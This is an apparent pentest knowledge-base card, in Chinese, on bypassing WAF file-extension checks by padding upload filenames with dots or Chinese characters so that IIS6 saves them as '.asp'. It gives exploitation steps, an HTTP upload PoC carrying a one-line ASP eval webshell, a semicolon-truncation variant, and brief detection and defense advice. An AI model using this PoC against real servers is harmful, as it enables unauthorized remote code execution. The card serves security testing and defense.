---
id: web-generic-file-upload-long-filename-dots-padding-waf-bypass
title: 超长文件名填充（大量点号/中文字符）绕过 WAF 后缀检测：WAF 长度截断看不到 .asp，IIS6 与应用改名逻辑仍按 .asp 落盘
type: scenario
domain: web
path: web/generic/file-upload
technique: long-filename-length-padding-waf-extension-bypass
tags:
- web
- file-upload
- waf-bypass
- filename
- length-bypass
- iis6
- asp
- webshell
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1539
  verified_at: '2026-12-22T16:36:52+08:00'
  notes: 已对照原文与 16/17 图核对：大量点号填充长文件名上传后以 shell+点号+.php 访问返回 phpinfo（图16），IIS6/ASP 环境下重命名后落盘 c:\inetpub\wwwroot\form\201611280150169056.asp（图17），与卡一致；原文未给 WAF 名称与长度阈值，长度截断机理为合理推断；dedup 除自身外无同链 verified 卡，related 候选构造均不同。未在目标环境复跑。
url: /docs/web/generic/file-upload/web-generic-file-upload-long-filename-dots-padding-waf-bypass/
draft: false
kb_aliases:
- 长文件名绕过 WAF
- 文件名点号填充
- shell......asp
- 中文长文件名
- 超长 filename 上传
- WAF 文件名长度截断
---

## 一句话结论

在文件名的基本名与扩展名之间塞入大量点号（或把基本名换成大量中文等非字母数字字符）把 `filename` 拉到超长：WAF 对 filename 的解析/匹配存在长度上限，截断后看不到末尾的 `.asp` 而放行；IIS6（以及按「除扩展名外部分」重命名的应用逻辑）按完整文件名的最后一个扩展名处理，文件仍以 `.asp` 落盘执行。

## 原理

- WAF 检测上传后缀时会对 `filename` 做定长缓冲区/最大长度截断或正则长度限制：文件名超过上限后，参与后缀匹配的只是前 N 个字符，末尾的 `.asp` 落在截断范围之外，黑名单/白名单判定落空，请求放行。
- 后端不同：IIS6 按最后一个 `.` 后的扩展名决定处理程序，长文件名（Windows 单段文件名上限 255 字符）照常保存；原文 17 图显示即使上传程序把「除扩展名外的部分」重命名成时间戳，落盘名仍以 `.asp` 结尾（`c:\inetpub\wwwroot\form\201611280150169056.asp`）。
- 原文给出两类填充：
  - 点号填充：`shell` + 大量 `.` + `asp`，如 `shell..................................asp`；16 图以 `shell` + 大量点号 + `.php` 上传后访问返回 phpinfo 页面，17 图在 IIS6/ASP 下应用重命名后落盘仍为 `.asp`。
  - 非字母数字填充：把基本名换成大量中文等非 ASCII 字符最大化拉长，如 `shell.asp;王王王……王.jpg`，必要时再叠加容器解析特性（IIS6 分号截断）。
- 本质是 WAF 与后端对 filename 长度处理不一致：WAF 截断后检测的对象 ≠ 后端实际落盘的名字。

## 触发条件

- 上传点前置 WAF 对 `filename` 有长度上限/截断，且截断后不再校验完整后缀；
- 后端/容器接受长文件名（IIS6 + Windows 实测），且按最终扩展名解析脚本；
- 上传目录可访问；攻击者可改包。

## 利用步骤

1. 正常 `shell.asp` 上传确认被 WAF 拦截。
2. 构造长文件名：`shell` 后跟大量点号（控制在 Windows 单段 255 字符上限内）再以 `.asp` 结尾；或基本名换成大量中文字符。
3. 发送上传；观察响应（原文返回 `Success Upload` 与 `Save Path ...\201611280150169056.asp`）。
4. 访问落盘路径确认 ASP 执行。

## PoC

```http
POST /form/ HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="file1";
filename="shell<此处填充大量点号，如 200 个 .>asp"
Content-Type: application/octet-stream

<%eval request("a")%>
------x--
```

非字母数字变体（与 IIS6 分号截断叠加）：`filename="shell.asp;王王王王……王.jpg"`。

## 变体与关联

- 关联：[[web-generic-file-upload-safedog4-content-disposition-junk-padding-waf-bypass]]（同属「超长字段让 WAF 取不到/看错 filename」，该卡是 Content-Disposition 行内垃圾参数填充、另一 WAF/后端环境）、[[web-generic-file-upload-iis6-semicolon-truncation-asp]]（分号截断，中文填充变体可叠加）、[[web-generic-file-upload-filename-fixed-length-truncation-aspx]]（反向：后端固定长度截断导致后缀改变）、[[web-generic-file-upload-dotless-filename-extension-waf-bypass]]（无点文件名让整个名字当扩展名）。
- 变体：填充字符可换成空格、`;`、`+`、中文等任意非字母数字；长度按目标 WAF 上限调整。
- 边界：WAF 若先做长度归一化/拒绝超长 filename（如 > 255 或 > 512 字节直接拦截），或后端限制文件名长度并截断后缀，则失效；原文未给出具体 WAF 长度阈值与受影响版本。

## 检测与防御

- 检测：filename 长度异常（远超 255 字节/含大量重复点号或非 ASCII 填充）的上传请求直接告警；对比 WAF 截断视图与完整 filename。
- 防御：WAF 对超长 filename 直接拒绝而非截断检测；后端按白名单生成随机文件名 + 固定安全后缀；上传目录禁止脚本执行。
